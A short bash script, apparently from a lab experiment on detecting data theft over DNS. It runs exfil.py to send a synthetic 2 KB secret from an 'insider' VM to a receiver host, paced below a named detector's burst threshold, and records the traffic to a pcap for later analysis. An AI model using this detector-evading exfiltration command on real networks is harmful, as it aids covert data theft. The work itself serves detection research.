#!/usr/bin/env bash
# Extra experiment: DNS exfiltration paced BELOW detector v2's burst threshold
# (about 15 names per minute instead of about 60). Uses a smaller 2 KB secret so it
# takes about 9 minutes. Recorded to pcaps/dns-stealth.pcap.
#
# Run on the INSIDER VM, inside this folder, while receiver.py is running on the receiver:
#     sudo bash run_stealth.sh <receiver-ip> [network-interface]
set -u
R="${1:?usage: sudo bash run_stealth.sh <receiver-ip> [network-interface]}"
IFACE="${2:-eth0}"
mkdir -p pcaps results
python3 make_secret.py --rows 30 --out secret-small.csv

echo "=== dns-stealth  (started $(date +%H:%M:%S), about 9 minutes) ==="
tcpdump -i "$IFACE" -w pcaps/dns-stealth.pcap host "$R" >/dev/null 2>&1 &
td=$!
sleep 2
python3 exfil.py --channel dns --profile stealth --receiver "$R" --file secret-small.csv \
  || echo "!!! dns-stealth failed - see the error above"
sleep 2
kill "$td"
wait "$td" 2>/dev/null

# give the files back to the normal user (this script runs with sudo)
chown -R "${SUDO_USER:-$USER}:" pcaps results secret-small.csv 2>/dev/null
echo "Done ($(date +%H:%M:%S)). Next: sudo bash analyze_all.sh <insider-ip> <receiver-ip>"
